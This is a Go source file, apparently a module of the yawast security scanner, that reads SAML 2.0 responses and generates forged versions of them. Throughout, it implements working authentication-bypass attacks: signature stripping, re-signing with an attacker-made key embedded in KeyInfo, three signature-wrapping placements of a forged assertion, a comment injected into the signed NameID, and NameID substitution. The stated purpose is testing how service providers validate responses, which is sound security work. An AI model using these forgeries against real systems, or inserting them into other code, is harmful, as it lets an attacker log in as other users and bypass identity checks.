// Package saml reads a SAML 2.0 response a service provider receives, and
// makes the forgeries that test how it checks one: the signature removed,
// the assertion re-signed with a key of yawast's own, a forged assertion
// wrapped around or beside the signed one (signature wrapping), a comment
// in the signed NameID, and a NameID changed. The signed assertion is
// edited as bytes, never reserialized, so where it must stay valid, it does.
package saml

import (
	"bytes"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"html"
	"regexp"
	"strings"

	"github.com/beevik/etree"
	dsig "github.com/russellhaering/goxmldsig"
)

var (
	// ErrNotSAML says a value isn't a SAML response.
	ErrNotSAML = errors.New("saml: not a SAML response")
	// ErrEncrypted says a response's assertion is encrypted (to the service
	// provider's key), so it can't be read or forged.
	ErrEncrypted = errors.New("saml: the assertion is encrypted")
)

// Decode reads a SAMLResponse form value (base64 of the XML).
func Decode(value string) ([]byte, error) {
	clean := strings.Map(func(r rune) rune {
		if r == '\n' || r == '\r' || r == ' ' || r == '\t' {
			return -1
		}
		return r
	}, value)
	xml, err := base64.StdEncoding.DecodeString(clean)
	if err != nil {
		return nil, ErrNotSAML
	}
	if !bytes.Contains(xml, []byte("urn:oasis:names:tc:SAML:2.0")) {
		return nil, ErrNotSAML
	}
	if assertionOpen.Find(xml) == nil {
		if bytes.Contains(xml, []byte("EncryptedAssertion")) {
			return nil, ErrEncrypted
		}
		return nil, ErrNotSAML
	}
	return xml, nil
}

// Encode is the form value of an XML response.
func Encode(xml []byte) string { return base64.StdEncoding.EncodeToString(xml) }

var (
	assertionOpen = regexp.MustCompile(`<(\w+:)?Assertion[\s>]`)
	signatureElem = regexp.MustCompile(`(?s)<(\w+:)?Signature[\s>].*?</(\w+:)?Signature>`)
	nameIDElem    = regexp.MustCompile(`(?s)(<(\w+:)?NameID[^>]*>)([^<]*)(</(\w+:)?NameID>)`)
	idAttr        = regexp.MustCompile(`\sID="([^"]*)"`)
)

// assertion finds the first assertion element: its span in xml.
func assertion(xml []byte) (start, end int, ok bool) {
	loc := assertionOpen.FindSubmatchIndex(xml)
	if loc == nil {
		return 0, 0, false
	}
	prefix := ""
	if loc[2] >= 0 {
		prefix = string(xml[loc[2]:loc[3]])
	}
	closing := []byte("</" + prefix + "Assertion>")
	i := bytes.Index(xml[loc[0]:], closing)
	if i < 0 {
		return 0, 0, false
	}
	return loc[0], loc[0] + i + len(closing), true
}

// NameID is the first NameID's text, unescaped.
func NameID(xml []byte) string {
	m := nameIDElem.FindSubmatch(xml)
	if m == nil {
		return ""
	}
	return html.UnescapeString(string(m[3]))
}

// StripSignatures removes every Signature element.
func StripSignatures(xml []byte) []byte { return signatureElem.ReplaceAll(xml, nil) }

// SetNameID replaces the first NameID's text.
func SetNameID(xml []byte, value string) []byte {
	done := false
	return nameIDElem.ReplaceAllFunc(xml, func(m []byte) []byte {
		if done {
			return m
		}
		done = true
		sm := nameIDElem.FindSubmatch(m)
		return append(append(append([]byte{}, sm[1]...), html.EscapeString(value)...), sm[4]...)
	})
}

// Forged is an identity no one has: yawast-<random>, at the domain of the
// NameID's address if it has one.
func Forged(nameID string) string {
	b := make([]byte, 4)
	_, _ = rand.Read(b)
	id := "yawast-saml-" + hex.EncodeToString(b)
	if _, domain, ok := strings.Cut(nameID, "@"); ok && domain != "" {
		return id + "@" + domain
	}
	return id
}

// evil is the first assertion, unsigned, with a new ID and the forged
// NameID: the assertion a wrapping attack slips in.
func evil(xml []byte, forged string) ([]byte, int, int, bool) {
	s, e, ok := assertion(xml)
	if !ok {
		return nil, 0, 0, false
	}
	a := StripSignatures(append([]byte{}, xml[s:e]...))
	b := make([]byte, 12)
	_, _ = rand.Read(b)
	a = idAttr.ReplaceAll(a, []byte(` ID="_yawast`+hex.EncodeToString(b)+`"`))
	return SetNameID(a, forged), s, e, true
}

// Wrapped are signature-wrapping forgeries of a response whose assertion is
// signed: the signed assertion kept as it is, and a forged one (unsigned,
// another ID, the forged NameID) placed where a service provider that
// reads the wrong assertion takes it. Keys name the placements.
func Wrapped(xml []byte, forged string) map[string][]byte {
	ev, s, e, ok := evil(xml, forged)
	if !ok {
		return nil
	}
	orig := xml[s:e]
	join := func(parts ...[]byte) []byte { return bytes.Join(parts, nil) }
	out := map[string][]byte{
		// The forged assertion first, the signed one after it.
		"forged assertion before the signed one": join(xml[:s], ev, orig, xml[e:]),
		// The forged assertion holding the signed one inside it.
		"the signed assertion inside the forged one": func() []byte {
			i := bytes.LastIndex(ev, []byte("</"))
			return join(xml[:s], ev[:i], orig, ev[i:], xml[e:])
		}(),
		// The forged assertion last.
		"forged assertion after the signed one": join(xml[:e], ev, xml[e:]),
	}
	return out
}

// CommentInNameID puts an XML comment in the signed NameID's text, which
// canonicalization drops (so the signature still holds), and returns what
// a parser that stops at the comment reads.
func CommentInNameID(xml []byte) ([]byte, string, bool) {
	m := nameIDElem.FindSubmatchIndex(xml)
	if m == nil {
		return nil, "", false
	}
	text := string(xml[m[6]:m[7]])
	cut := strings.Index(text, "@")
	if cut <= 0 {
		cut = len(text) / 2
	}
	if cut <= 0 || cut >= len(text) {
		return nil, "", false
	}
	pos := m[6] + cut
	out := bytes.Join([][]byte{xml[:pos], []byte("<!---->"), xml[pos:]}, nil)
	return out, html.UnescapeString(text[:cut]), true
}

// SelfSigned is the response with its signatures removed, the NameID set to
// forged, and the assertion signed with a key yawast makes up, its
// certificate in KeyInfo: a service provider that verifies with the key
// the response carries takes it.
func SelfSigned(xml []byte, forged string) ([]byte, error) {
	doc := etree.NewDocument()
	if err := doc.ReadFromBytes(SetNameID(StripSignatures(xml), forged)); err != nil {
		return nil, err
	}
	var target *etree.Element
	for _, el := range doc.FindElements("//*") {
		if el.Tag == "Assertion" {
			target = el
			break
		}
	}
	if target == nil {
		return nil, ErrNotSAML
	}
	// The namespaces the assertion inherits, declared on it, so its
	// canonical form is the one a verifier computes.
	for p := target.Parent(); p != nil; p = p.Parent() {
		for _, a := range p.Attr {
			if (a.Space == "xmlns" || (a.Space == "" && a.Key == "xmlns")) && target.SelectAttr(a.FullKey()) == nil {
				target.CreateAttr(a.FullKey(), a.Value)
			}
		}
	}
	ctx := dsig.NewDefaultSigningContext(dsig.RandomKeyStoreForTest())
	ctx.Canonicalizer = dsig.MakeC14N10ExclusiveCanonicalizerWithPrefixList("")
	if err := ctx.SetSignatureMethod(dsig.RSASHA256SignatureMethod); err != nil {
		return nil, err
	}
	signed, err := ctx.SignEnveloped(target)
	if err != nil {
		return nil, err
	}
	parent := target.Parent()
	parent.InsertChildAt(target.Index(), signed)
	parent.RemoveChild(target)
	out, err := doc.WriteToBytes()
	if err != nil {
		return nil, err
	}
	return signatureAfterIssuer(out), nil
}

// signatureAfterIssuer moves the assertion's signature (appended last when
// signed) to just after its Issuer, where SAML's schema puts it. It's moved
// as bytes: the enveloped transform removes it wherever it is, so the text
// around both places stays exactly as signed (moving it in the tree upset
// the whitespace beside it).
func signatureAfterIssuer(xml []byte) []byte {
	s, e, ok := assertion(xml)
	if !ok {
		return xml
	}
	a := xml[s:e]
	sig := signatureElem.FindIndex(a)
	iss := regexp.MustCompile(`</(\w+:)?Issuer>`).FindIndex(a)
	if sig == nil || iss == nil || iss[1] > sig[0] {
		return xml
	}
	moved := bytes.Join([][]byte{a[:iss[1]], a[sig[0]:sig[1]], a[iss[1]:sig[0]], a[sig[1]:]}, nil)
	return bytes.Join([][]byte{xml[:s], moved, xml[e:]}, nil)
}
